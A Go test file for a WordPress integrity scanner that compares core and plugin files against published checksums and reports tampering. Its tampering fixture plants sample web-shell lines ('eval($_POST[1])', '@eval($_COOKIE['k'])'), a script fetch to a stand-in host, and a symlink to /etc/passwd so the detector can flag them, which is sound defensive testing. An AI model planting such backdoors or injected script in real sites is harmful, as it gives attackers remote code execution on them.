package acctforensics

import (
	"context"
	"crypto/md5"
	"encoding/hex"
	"errors"
	"net/http"
	"net/http/httptest"
	"os"
	"path/filepath"
	"strings"
	"sync/atomic"
	"testing"
	"time"
)

func md5hex(s string) string {
	h := md5.Sum([]byte(s))
	return hex.EncodeToString(h[:])
}

// fakeSource serves fixed sets; a missing key is "none published".
type fakeSource struct {
	core    map[string]map[string][]string // version_locale
	plugins map[string]map[string][]string // slug/version
	err     error
}

func (f *fakeSource) Core(_ context.Context, v, l string) (map[string][]string, error) {
	return f.core[v+"_"+l], f.err
}

func (f *fakeSource) Plugin(_ context.Context, slug, v string) (map[string][]string, error) {
	return f.plugins[slug+"/"+v], f.err
}

// checksumFixture: one install whose core and akismet match their sets,
// then the test tampers with files.
func checksumFixture(t *testing.T) (*fixture, *fakeSource) {
	f := newFixture(t)
	core := map[string]string{
		"index.php":                    "<?php require 'wp-blog-header.php';",
		"wp-login.php":                 "<?php // login",
		"wp-admin/admin.php":           "<?php // core",
		"wp-includes/version.php":      "<?php\n$wp_version = '6.5.2';\n$wp_local_package = 'el';\n",
		"wp-includes/js/jquery.min.js": "/* jquery */",
		"wp-includes/css/x.css":        "body{}",
		"wp-content/index.php":         "<?php // Silence",
	}
	sums := map[string][]string{}
	for rel, body := range core {
		f.write(filepath.Join("public_html", rel), body)
		sums[rel] = []string{md5hex(body)}
	}
	sums["readme.html"] = []string{md5hex("gone")} // missing on disk
	f.write("public_html/wp-config.php", "<?php define('DB_NAME','acme_wp'); $table_prefix='wp_';")
	plugin := map[string]string{
		"akismet.php":       "<?php\n/*\nPlugin Name: Akismet\nVersion: 5.3\n*/",
		"class.akismet.php": "<?php // class",
		"readme.txt":        "=== Akismet ===",
	}
	psums := map[string][]string{}
	for rel, body := range plugin {
		f.write(filepath.Join("public_html/wp-content/plugins/akismet", rel), body)
		psums[rel] = []string{"0000", md5hex(body)} // a rebuilt release lists two
	}
	f.write("public_html/wp-content/plugins/premium/premium.php", "<?php\n/* Plugin Name: Premium\n * Version: 2.0 */")
	return f, &fakeSource{
		core:    map[string]map[string][]string{"6.5.2_el": sums},
		plugins: map[string]map[string][]string{"akismet/5.3": psums},
	}
}

func TestChecksums_CleanInstall(t *testing.T) {
	f, src := checksumFixture(t)
	s := f.scanner(os.Getuid())
	s.ChecksumSource = src
	r, err := s.Checksums(context.Background(), ChecksumOptions{User: "acme"})
	if err != nil {
		t.Fatal(err)
	}
	if len(r.Installs) != 1 || r.Truncated {
		t.Fatalf("report = %+v", r)
	}
	ic := r.Installs[0]
	c := ic.Core
	if ic.WPVersion != "6.5.2" || ic.Locale != "el" || c.Unverified != "" || c.Checked != 6 || c.ModifiedCount != 0 || c.ExtraPHPCount != 0 || c.Missing != 1 {
		t.Fatalf("core = %+v (install %+v)", c, ic)
	}
	if len(ic.Plugins) != 2 || ic.Plugins[0].Slug != "akismet" || ic.Plugins[0].Version != "5.3" || ic.Plugins[0].Checked != 3 {
		t.Fatalf("plugins = %+v", ic.Plugins)
	}
	if len(ic.PluginsUnverified) != 1 || ic.PluginsUnverified[0] != "premium" {
		t.Fatalf("unverified = %v", ic.PluginsUnverified)
	}
	for _, fd := range r.Findings {
		if fd.Severity != "info" {
			t.Errorf("a clean install has a %s finding: %+v", fd.Severity, fd)
		}
	}
}

func TestChecksums_Tampering(t *testing.T) {
	f, src := checksumFixture(t)
	f.write("public_html/wp-includes/js/jquery.min.js", "/* jquery */;fetch('//x.example/s')")
	f.write("public_html/wp-includes/css/x.css", "body{color:red}")
	f.write("public_html/wp-includes/class-wp-cache.php", "<?php eval($_POST[1]);")
	f.write("public_html/wp-xmlrpc-old.php", "<?php")
	f.write("public_html/wp-content/plugins/akismet/class.akismet.php", "<?php // class\n@eval($_COOKIE['k']);")
	f.write("public_html/wp-content/plugins/akismet/_inc/x.php", "<?php")
	if err := os.Remove(filepath.Join(f.home, "public_html/wp-admin/admin.php")); err != nil {
		t.Fatal(err)
	}
	if err := os.Symlink("/etc/passwd", filepath.Join(f.home, "public_html/wp-admin/admin.php")); err != nil {
		t.Fatal(err)
	}
	s := f.scanner(os.Getuid())
	s.ChecksumSource = src
	r, err := s.Checksums(context.Background(), ChecksumOptions{User: "acme"})
	if err != nil {
		t.Fatal(err)
	}
	for _, want := range []struct{ kind, sub string }{
		{"core_modified", "wp-admin/admin.php (a symlink"},
		{"core_extra_php", "wp-includes/class-wp-cache.php"},
		{"core_root_extra_php", "wp-xmlrpc-old.php"},
		{"core_modified_other", "x.css"},
		{"plugin_modified", "class.akismet.php"},
		{"plugin_extra_php", "_inc/x.php"},
		{"plugins_unverified", "premium"},
	} {
		if !hasChecksumFinding(r, want.kind, want.sub) {
			t.Errorf("missing finding %s ~ %q: %+v", want.kind, want.sub, r.Findings)
		}
	}
	if c := r.Installs[0].Core; c.ModifiedCount != 2 {
		t.Errorf("core modified = %v, want the symlink and jquery", c.Modified)
	}
	if hasChecksumFinding(r, "core_root_extra_php", "wp-config.php") {
		t.Error("wp-config.php is the site's own, not an extra")
	}
}

func hasChecksumFinding(r *ChecksumReport, kind, contains string) bool {
	for _, fd := range r.Findings {
		if fd.Kind == kind && strings.Contains(fd.Detail, contains) {
			return true
		}
	}
	return false
}

func TestChecksums_LocaleFallbackAndUnknowns(t *testing.T) {
	f, src := checksumFixture(t)
	src.core["6.5.2_en_US"] = src.core["6.5.2_el"]
	delete(src.core, "6.5.2_el")
	s := f.scanner(os.Getuid())
	s.ChecksumSource = src
	r, err := s.Checksums(context.Background(), ChecksumOptions{User: "acme", NoPlugins: true})
	if err != nil {
		t.Fatal(err)
	}
	if c := r.Installs[0].Core; !strings.Contains(c.Source, "en_US (no el checksums") || len(r.Installs[0].Plugins) != 0 {
		t.Fatalf("core = %+v plugins = %v", c, r.Installs[0].Plugins)
	}
	// A failed fetch is unknown, never clean.
	src.err = errors.New("dial tcp: timeout")
	r, _ = s.Checksums(context.Background(), ChecksumOptions{User: "acme"})
	if !hasChecksumFinding(r, "core_unverified", "unavailable") {
		t.Fatalf("findings = %+v", r.Findings)
	}
	s.ChecksumSource = nil
	r, _ = s.Checksums(context.Background(), ChecksumOptions{User: "acme"})
	if !hasChecksumFinding(r, "core_unverified", "no checksum source") {
		t.Fatalf("findings = %+v", r.Findings)
	}
	if _, err := s.Checksums(context.Background(), ChecksumOptions{User: "acme", Install: "nope"}); !errors.Is(err, ErrNoInstall) {
		t.Fatalf("unknown install: %v", err)
	}
	if r, err := s.Checksums(context.Background(), ChecksumOptions{User: "acme", Install: "public_html"}); err != nil || len(r.Installs) != 1 {
		t.Fatalf("install by relative path: %v %+v", err, r)
	}
}

func TestChecksums_BudgetTruncates(t *testing.T) {
	f, src := checksumFixture(t)
	s := f.scanner(os.Getuid())
	s.ChecksumSource = src
	s.ChecksumBudget = time.Nanosecond
	r, err := s.Checksums(context.Background(), ChecksumOptions{User: "acme"})
	if err != nil {
		t.Fatal(err)
	}
	if !r.Truncated || r.Findings[0].Kind != "scan_truncated" || r.Installs[0].Core.Missing != 0 {
		t.Fatalf("truncated=%v findings=%+v core=%+v", r.Truncated, r.Findings, r.Installs[0].Core)
	}
}

func TestWPOrgSource_FetchParseCache(t *testing.T) {
	var hits atomic.Int32
	srv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		hits.Add(1)
		switch {
		case r.URL.Path == "/core/" && r.URL.Query().Get("version") == "6.5.2":
			w.Write([]byte(`{"checksums":{"index.php":"aa","wp-login.php":"bb"}}`))
		case r.URL.Path == "/core/":
			w.Write([]byte(`{"checksums":false}`))
		case r.URL.Path == "/plugins/akismet/5.3.json":
			w.Write([]byte(`{"plugin":"akismet","files":{"a.php":{"md5":"11","sha256":"x"},"b.php":{"md5":["22","33"],"sha256":["y","z"]}}}`))
		case r.URL.Path == "/plugins/broken/1.0.json":
			w.WriteHeader(http.StatusBadGateway)
		default:
			http.NotFound(w, r)
		}
	}))
	defer srv.Close()
	s := &WPOrgSource{CacheDir: t.TempDir(), CoreURL: srv.URL + "/core/", PluginURL: srv.URL + "/plugins/"}
	ctx := context.Background()

	c, err := s.Core(ctx, "6.5.2", "en_US")
	if err != nil || len(c) != 2 || c["index.php"][0] != "aa" {
		t.Fatalf("core = %v %v", c, err)
	}
	if c, err := s.Core(ctx, "9.9", "en_US"); err != nil || c != nil {
		t.Fatalf("unknown release: %v %v", c, err)
	}
	p, err := s.Plugin(ctx, "akismet", "5.3")
	if err != nil || p["a.php"][0] != "11" || len(p["b.php"]) != 2 {
		t.Fatalf("plugin = %v %v", p, err)
	}
	if p, err := s.Plugin(ctx, "premium", "2.0"); err != nil || p != nil {
		t.Fatalf("404: %v %v", p, err)
	}
	if _, err := s.Plugin(ctx, "broken", "1.0"); err == nil {
		t.Fatal("a 502 is an error, not none published")
	}
	if _, err := s.Plugin(ctx, "../x", "1.0"); err == nil {
		t.Fatal("a slug with a path must be refused")
	}
	n := hits.Load()
	// Cached: sets and "none" (within its TTL) are not fetched again.
	s.Core(ctx, "6.5.2", "en_US")
	s.Plugin(ctx, "akismet", "5.3")
	s.Plugin(ctx, "premium", "2.0")
	if hits.Load() != n {
		t.Fatalf("cache missed: %d fetches after %d", hits.Load(), n)
	}
	s.NoneTTL = time.Nanosecond
	s.Plugin(ctx, "premium", "2.0")
	if hits.Load() != n+1 {
		t.Fatal("an expired none must be fetched again")
	}
	if st, err := os.Stat(filepath.Join(s.CacheDir, "plugins")); err != nil || st.Mode().Perm() != 0o700 {
		t.Fatalf("cache dir: %v %v", st, err)
	}
}
